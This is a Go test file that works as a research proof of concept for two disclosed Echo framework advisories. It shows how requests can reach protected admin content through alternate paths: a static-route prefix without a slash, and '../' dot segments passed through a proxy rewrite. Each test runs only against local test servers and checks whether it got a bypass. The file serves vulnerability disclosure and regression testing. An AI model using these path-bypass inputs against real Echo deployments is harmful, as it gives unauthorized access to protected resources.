package echo_test

// Research PoC for GHSA-76qj-xf66-r429 and GHSA-w5j2-g3fc-pwr6 (both fixed in Echo v5.4.7 / v4.16.6).
// Copy into the root of an Echo checkout at a vulnerable tag and run: go test -run TestPoC -v .

// Local PoC tests (Echo v5). Each test sets up an app that protects /…/admin/* and then requests the
// same protected resource through an alternative path. A test logs BYPASS when the protected content
// is returned without credentials.

import (
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/labstack/echo/v5"
	"github.com/labstack/echo/v5/middleware"
)

const secret = "PRIVATE_MARKER"

func fixture(t *testing.T) string {
	dir := t.TempDir()
	must := func(err error) {
		if err != nil {
			t.Fatal(err)
		}
	}
	must(os.MkdirAll(filepath.Join(dir, "public", "admin"), 0o755))
	must(os.WriteFile(filepath.Join(dir, "public", "admin", "private.txt"), []byte(secret), 0o644))
	must(os.WriteFile(filepath.Join(dir, "public", "app.js"), []byte("public js"), 0o644))
	return dir
}

// requireAuth is the app's access control: only requests with the right header pass.
func requireAuth(next echo.HandlerFunc) echo.HandlerFunc {
	return func(c *echo.Context) error {
		if c.Request().Header.Get("Authorization") != "Bearer admin" {
			return c.String(http.StatusUnauthorized, "auth required")
		}
		return next(c)
	}
}

func get(e *echo.Echo, target string) (int, string) {
	req := httptest.NewRequest(http.MethodGet, target, nil)
	rec := httptest.NewRecorder()
	e.ServeHTTP(rec, req)
	return rec.Code, rec.Body.String()
}

func report(t *testing.T, label, guarded, alias string, e *echo.Echo) {
	gc, gb := get(e, guarded)
	ac, ab := get(e, alias)
	verdict := "blocked"
	if strings.Contains(ab, secret) {
		verdict = "BYPASS"
	}
	t.Logf("[%s] GET %s -> %d %q | GET %s -> %d %q => %s", label, guarded, gc, trim(gb), alias, ac, trim(ab), verdict)
}

func trim(s string) string {
	if len(s) > 40 {
		return s[:40]
	}
	return strings.TrimSpace(s)
}

// Advisory GHSA-76qj-xf66-r429 (A1): e.Static("/assets", root) registers "/assets*"; a guard group on /assets/admin does not cover /assetsadmin/….
func TestPoC_A1_StaticPrefixWithoutSlash(t *testing.T) {
	dir := fixture(t)
	e := echo.New()
	e.Filesystem = os.DirFS(dir)
	e.Group("/assets/admin", requireAuth) // protect the admin sub-tree of the static root
	e.Static("/assets", "public")
	report(t, "A1 e.Static + auth group", "/assets/admin/private.txt", "/assetsadmin/private.txt", e)

	e2 := echo.New()
	e2.Filesystem = os.DirFS(dir)
	e2.GET("/assets/admin/*", func(c *echo.Context) error { return c.String(http.StatusForbidden, "forbidden") })
	e2.Static("/assets", "public")
	report(t, "A1 e.Static + guard route", "/assets/admin/private.txt", "/assetsadmin/private.txt", e2)
}

// Advisory GHSA-w5j2-g3fc-pwr6 (B1): Proxy Rewrite resolves dot segments after routing, so /api/x/../admin/... reaches the upstream /admin/....
func TestPoC_B1_ProxyRewriteDotSegments(t *testing.T) {
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasPrefix(r.URL.Path, "/admin/") {
			io.WriteString(w, secret+" upstream saw "+r.URL.Path)
			return
		}
		io.WriteString(w, "upstream saw "+r.URL.Path)
	}))
	defer upstream.Close()
	u, _ := url.Parse(upstream.URL)
	e := echo.New()
	e.Group("/api/admin", requireAuth) // admin API needs auth at the gateway
	e.Group("/api", middleware.ProxyWithConfig(middleware.ProxyConfig{
		Balancer: middleware.NewRoundRobinBalancer([]*middleware.ProxyTarget{{URL: u}}),
		Rewrite:  map[string]string{"/api/*": "/$1"},
	}))
	report(t, "B1 Proxy Rewrite", "/api/admin/secret", "/api/x/../admin/secret", e)
}
